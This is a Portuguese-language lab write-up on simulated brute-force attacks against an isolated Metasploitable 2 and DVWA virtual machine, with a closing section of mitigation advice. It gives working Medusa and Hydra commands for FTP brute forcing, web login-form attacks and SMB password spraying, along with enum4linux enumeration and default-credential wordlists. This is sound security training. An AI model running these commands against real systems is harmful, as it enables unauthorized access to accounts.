# Simulação de Ataques de Força Bruta e Medidas de Mitigação com Kali Linux e Medusa

> **Aviso de Escopo e Uso Ético:** Este projeto foi desenvolvido exclusivamente para fins educacionais em ambiente de laboratório isolado (rede *Host-Only*), com sistemas intencionalmente vulneráveis.
> Nenhuma técnica aqui descrita deve ser executada contra sistemas sem autorização prévia e formal.

---

## 1. Objetivo do Projeto

Demonstrar, de forma prática e controlada, a execução de diferentes variações de ataques baseados em tentativa de credenciais utilizando a ferramenta **Medusa e Hydra** no **Kali Linux**, avaliando o impacto da 
exposição de serviços com autenticação fraca e documentando medidas técnicas de prevenção e detecção.

### Cenários abordados
* Força bruta contra serviço **FTP** (porta `21`).
* Automação de tentativas de autenticação em formulário web (**DVWA** — módulo *Brute Force*).
* Enumeração de contas e **Password Spraying** contra serviço **SMB** (portas `139`/`445`).

---

## 2. Arquitetura e Configuração do Ambiente

O laboratório foi configurado no **Oracle VirtualBox** utilizando uma interface de rede interna (*Host-Only*), garantindo o isolamento completo em relação à rede externa.

| Máquina Virtual | Sistema / Aplicação | Função no Laboratório | Endereço IP (Host-Only) |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | Execução de reconhecimento, enumeração e ataques com Medusa e hydra | `192.168.56.101` |
| **Alvo 1** | Metasploitable 2 | Exposição dos serviços FTP, SMB e aplicação web DVWA | `192.168.56.102` |

### Verificação inicial de conectividade e serviços
Antes da execução dos testes, foi validada a comunicação entre as VMs e o estado dos serviços no alvo:

```bash
ping -c 4 192.168.56.102
nmap -sV -p 21,80,139,445 192.168.56.102
```
---

## 3. Wordlists Utilizadas
Para manter os testes rápidos, determinísticos e reproduzíveis no ambiente de estudo, foram criadas listas reduzidas de usuários e senhas:

```bash
echo -e "user\nmsfadmin\nadmin\nroot\nservice" > user.txt
echo -e "123456\npassword\nmsfadmin\nadmin\nqwerty" > pass.txt
```

## 4. Execução dos Testes Simulados
### 4.1. Força Bruta em FTP
Teste paralelo de combinações de usuário e senha contra o serviço FTP utilizando o módulo ftp do Medusa:

```bash
medusa -h 192.168.56.102 -U user.txt -P pass.txt -M ftp -t 6
```

Resultado obtido: [ACCOUNT FOUND] Host: 192.168.56.102 User: msfadmin Password: msfadmin 
Validação manual: Acesso confirmado via cliente ftp 192.168.56.102 utilizando a credencial descoberta.

### 4.2. Automação de Tentativas em Formulário Web (DVWA)
Com o DVWA configurado no nível de segurança Low, foram inspecionados os parâmetros da requisição (username, password, Login) e os cookies de sessão (PHPSESSID e security=low).

```bash
medusa -h 192.168.56.102 -U user.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```
Resultado obtido: Muitos falsos positivos

# Atenção! Teste de autenticação em formulário web (DVWA)

Durante o teste de força bruta contra o formulário /dvwa/login.php no alvo 192.168.56.102, observou-se que o comando original com parâmetros do tipo PAGE:, FORM: e FAIL= não corresponde à sintaxe esperada pelos módulos do Medusa v2.3. 
O módulo http.mod foca em autenticação HTTP (BASIC, DIGEST, NTLM) sem suporte nativo a campos de formulário HTML e validação textual de falha de login, o que originou avisos de método inválido e falsos positivos na leitura das respostas. 
Já o módulo web-form.mod aceita parâmetros específicos de formulário, mas apresentou erro 302 (redirecionamento HTTP) no comportamento observado no alvo. Ao adaptar o teste para o Hydra com o módulo http-post-form, a estrutura de página, 
campos POST (username=^USER^&password=^PASS^&Login=Login) e condição de falha (F=Login failed) passou a corresponder ao formato esperado para formulários web, permitindo validar de forma mais consistente as credenciais funcionais 
no ambiente de laboratório.

```bash
hydra -L user.txt -P pass.txt 192.168.56.102 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -t 6
```

Resultado obtido: Credencial válida identificada para o usuário admin.
Validação manual: Autenticação realizada diretamente pela interface web do DVWA.

### 4.3. Enumeração de Usuários e Password Spraying em SMB
Para evitar bloqueios por múltiplas tentativas em uma mesma conta, primeiro foram enumerados os usuários válidos do sistema via SMB e, em seguida, testada uma senha única contra toda a lista:

Enumeração de contas:

```bash
enum4linux -a 192.168.56.102 | tee enum4_output.txt
```
Os usuários identificados foram armazenados em enum4_output.txt

Criação de listas e Execução do Password Spraying (smbnt):

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt                                                                                                
echo -e "123456\npassword\nmsfadmin\nadmin\nqwerty" > senhas_spray.txt                                                                                       
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

```
Resultado obtido: Conta(s) válida(s) identificada(s) sem disparar bloqueio intensivo por usuário único.

Validação manual: Listagem de compartilhamentos validada com ```smbclient -L //192.168.56.102 -U msfadmin```.

## 5. Recomendações de Prevenção e Mitigação

Com base nas análises realizadas, as vulnerabilidades identificadas evidenciam lacunas críticas tanto nos mecanismos de autenticação quanto no controle de acesso e na visibilidade 
do ambiente. Para elevar a postura de segurança e reduzir a superfície de ataque, recomenda-se a adoção das seguintes medidas de mitigação: No que diz respeito à política de credenciais, 
o uso de senhas padrão, curtas ou previsíveis expõe o ambiente a ataques triviais de adivinhação. É fundamental exigir senhas longas e complexas, bloquear o uso de credenciais já conhecidas 
em vazamentos e implantar a Autenticação Multifator (MFA) como camada adicional de proteção. Na aplicação web (DVWA), a ausência de limite de tentativas e de atraso entre requisições facilita 
ataques automatizados de força bruta. Como correção, deve-se implementar controle de taxa (rate limiting) por endereço IP e por conta, aplicar atraso progressivo (exponential backoff) e inserir 
mecanismos de desafio, como CAPTCHA, após falhas consecutivas de login.Em relação ao serviço FTP, a autenticação em texto claro e a permissão de tentativas ilimitadas representam um risco elevado 
de interceptação e comprometimento. Recomenda-se substituir o protocolo por alternativas seguras, como SFTP ou FTPS, desativar contas anônimas ou padrão e restringir o acesso por meio de regras de firewall. 
No serviço SMB, foi observada a enumeração anônima de usuários e a exposição indevida de compartilhamentos. Para mitigar esse vetor, é necessário desativar as null sessions (bloqueando a enumeração anônima), 
desabilitar o protocolo legado SMBv1, aplicar políticas de bloqueio de conta e segmentar o acesso ao serviço na rede. Por fim, quanto ao monitoramento e resposta, a falta de visibilidade sobre picos de 
falhas de login dificulta a detecção precoce de incidentes. A recomendação é centralizar os logs de autenticação em uma solução de SIEM e configurar alertas automatizados tanto para múltiplas 
falhas originadas do mesmo IP (brute force) quanto para falhas distribuídas em vários usuários (password spraying). A implementação coordenada dessas ações fortalecerá significativamente a resiliência do 
ambiente contra acessos não autorizados e tentativas de exploração automatizadas.









